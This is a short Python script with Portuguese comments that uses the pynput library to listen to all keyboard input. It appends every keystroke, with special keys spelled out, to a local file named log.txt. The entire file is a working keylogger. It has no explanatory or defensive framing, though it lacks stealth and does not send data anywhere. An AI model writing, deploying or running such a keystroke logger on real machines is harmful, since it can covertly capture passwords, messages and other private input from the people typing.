from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}


def on_press(key):
    try:
        # se for uma tecla normal
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        # teclas especiais que não tem .char
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write("\n[ESC]\n")
            elif key in IGNORAR:
                # ignorar teclas modificadoras (shift, ctrl, etc)
                pass
            else:
                # outras teclas especiais: registrar nome entre colchetes
                f.write(f"[{key}]")


if __name__ == "__main__":
    # inicia o listener apenas se executado como script principal
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
